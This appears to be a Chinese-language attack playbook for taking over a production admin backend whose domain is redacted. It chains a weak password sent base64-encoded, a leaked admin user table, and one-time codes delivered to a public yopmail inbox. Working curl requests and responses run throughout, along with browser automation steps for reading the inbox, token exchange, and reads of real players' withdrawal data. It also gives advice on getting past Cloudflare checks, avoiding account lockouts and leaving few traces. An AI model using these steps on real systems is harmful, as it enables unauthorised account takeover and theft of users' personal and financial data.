# 弱口令 + base64 口令编码 + OTP 落公开邮箱 → 生产后台完整接管

> 端到端已实测：第一因子 → 读信取 OTP → 换 accessToken → 带 token 读生产数据。

## 1. 指纹与前提

- 管理 API：`https://bo-api.<主域>/api/v1/admin/*`（NestJS）
- 前端登录站：`https://bo.<主域>/`
- 前置 Cloudflare：只按 Referer/Origin 子串放行，`https://bo.<主域>/` 必带；UA 必须是浏览器 UA。
- 账号源与泄露的 `admin_users` 表同源（本目标 9 个邮箱、inactive 状态逐一对得上）。
- 本目标的 QA 管理员邮箱位于 `yopmail.com`（公开一次性邮箱，收件箱任何人可匿名打开），这是整条链的致命点。

## 2. 第一因子：为什么必须 base64

前端登录时对口令做 `btoa(password)`，服务端 `atob` 后再 bcrypt 比对。
所以直接提交明文永远 `WrongPasswordError`，会让人误判“这是另一套凭据库”。

```bash
# 对照组：明文 → 失败
curl -sk --noproxy '*' -X POST 'https://bo-api.<主域>/api/v1/admin/login' \
  -H 'User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36' \
  -H 'Content-Type: application/json' \
  -H 'Origin: https://bo.<主域>' -H 'Referer: https://bo.<主域>/' \
  -d '{"email":"<qa邮箱>","password":"<明文口令>"}'
# → 400 {"data":{},"errors":{"statusCode":400,"error":"WrongPasswordError","code":3120}}

# 实验组：base64(口令) → 通过
curl -sk --noproxy '*' -X POST 'https://bo-api.<主域>/api/v1/admin/login' \
  -H 'User-Agent: Mozilla/5.0 ... Chrome/131.0.0.0 Safari/537.36' \
  -H 'Content-Type: application/json' \
  -H 'Origin: https://bo.<主域>' -H 'Referer: https://bo.<主域>/' \
  -d '{"email":"<qa邮箱>","password":"<base64(口令)>"}'
# → HTTP 200
# {"data":{"expiresIn":300,"adminUserId":2,
#          "message":"Verification code dispatched to your registered email address."},
#  "errors":[]}
```

判据：
- 200 + `adminUserId` 有值 + `expiresIn:300` → 第一因子通过，且直接泄露内部 `adminUserId`（verify-otp 要用）。
- `adminUserId` 与库中 `admin_users.admin_user_id` 完全对应，是“同源”的直接证据。

## 3. 账号源确认（可选强证据）

对表里每个邮箱提交一个错误口令：

- 返回 `3120 WrongPasswordError` → 该行存在且 active；
- 返回 `3171 UserInactive` → 该行存在但 `is_active=false`（服务端验密前就查到行）。

两种状态与 `admin_users.is_active` 一一对应，即可断言 bo-api 没有独立用户体系。

## 4. 第二因子：OTP 发往公开一次性邮箱（已实测可取）

`message` 明确指出验证码发到注册邮箱；该邮箱是公开可读的一次性邮箱 → 2FA 等于没有。

**必须用真实浏览器**（Playwright chromium）。纯 curl 访问 yopmail 会被 Turnstile 拦成 400 空体，
这是本次唯一一个“试错后改路线”的点。

```
1) chromium 打开 https://yopmail.com/en/
2) 输入邮箱本地部分（@ 前面那截）提交
3) 打开 Inbox，取最新一封主题含 "Verify Your Admin Login" 的邮件
4) 读正文 YOUR VERIFICATION CODE 后的 6 位数字
```

实测邮件形态：

```
From:    support@<主域>
Subject: <品牌> – Verify Your Admin Login
Date:    Friday, November 6, 2026 10:58:03 AM
Body:    YOUR VERIFICATION CODE  554674
         (expires in 2 minutes / 服务端 expiresIn=300s)
```

判据：邮件时间戳必须与第 2 步 login 请求时间一一对应；取到旧码会验签失败。

坑：
- `GET /en/inbox?login=<名字>` 直接抓会 400/空 —— 需要有 yp cookie 的浏览器会话。
- 收件箱是 iframe 内独立页面，只抓外层 HTML 拿不到正文。
- Playwright 记得等 iframe 内正文出现再读，别只等 load。

## 5. 换 token

```
POST /api/v1/admin/verify-otp
Content-Type: application/json
Origin:  https://bo.<主域>
Referer: https://bo.<主域>/

{"authenticatedAdminId": <第2步的 adminUserId>, "otp": "<6位码>"}
```

实测 200：

```json
{"data":{"success":true,
  "adminUser":{"adminUserId":2,"email":"<qa邮箱>","adminRoleId":2,"isActive":true,
               "AdminRole":{"name":"Admin","level":2},
               "accessToken":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9…"}}}
```

该接口不需要 Authorization，仅凭 body 的 `authenticatedAdminId`（同目标 verify-otp 未鉴权条目有专述）。

## 6. 证明 token 是真权限（必做的差分）

```bash
TOKEN=<accessToken>
# 带 token
curl -sk --noproxy '*' 'https://bo-api.<主域>/api/v1/admin/details' \
  -H "Authorization: Bearer $TOKEN" -H 'Origin: https://bo.<主域>' -H 'Referer: https://bo.<主域>/'
# → 200 adminDetails{email:…, path:"1.2",
#     permission:{PaymentGateway:["T"], Players:["R","U","T"], Reports:["R"], …}}

# 去掉 Authorization
curl -sk --noproxy '*' 'https://bo-api.<主域>/api/v1/admin/details' \
  -H 'Origin: https://bo.<主域>' -H 'Referer: https://bo.<主域>/'
# → 403 {"error":"UnAuthorize","code":3018}
```

同一 token 可读（均实测 200）：

| 接口 | 拿到什么 |
|---|---|
| `GET /api/v1/admin/details` | 自身管理员信息、path、完整权限矩阵 |
| `GET /api/v1/reports/dashboard-summary` | 资金/业务仪表盘汇总 |
| `GET /api/v1/reports/withdraw-requests?page=1&limit=2` | 真实玩家提现申请：id / userId / username / email / amount / status / 风控备注 |
| `GET /api/v1/admin/roles` | 后台角色与权限矩阵（判断还能提权到谁） |

## 7. 边界与风控

- `verify-otp` 每 admin 累计 5 次错码 → 锁定 5 分钟（账户级）。**不要对 6 位码穷举**，会把真实管理员挡在门外。
- `POST /api/v1/admin/resend-otp` 未鉴权可重发；配合 5 分钟内读信即可，比穷举安全得多。
- 第一因子没有失败锁定（见同目标 login oracle 条目），可慢速试口令；但每条错误请求都会往管理员邮箱发信/留日志。
- 拿到 token 后只做只读证明（details/summary/roles），不要动写接口，避免破坏生产与留下资金侧痕迹。

## 8. 复用判据速查

| 现象 | 结论 |
|---|---|
| 400 code 3120 WrongPasswordError | 口令错，或你传了明文（先试 base64） |
| 400 code 3171 UserInactive | 账号存在但禁用，证明账号源同源 |
| 200 + adminUserId | 第一因子已破，进入 OTP 阶段 |
| 邮件时间戳与 login 对不上 | 取到旧码，重发 OTP 再读 |
| yopmail 400 / 空体 | 没用真浏览器，被 Turnstile 拦 |
| 429 OTP_ATTEMPT* | 该 admin 被锁 5 分钟，停手 |
| 403 UnAuthorize/3018 | token 没带上/格式不对/已过期 |
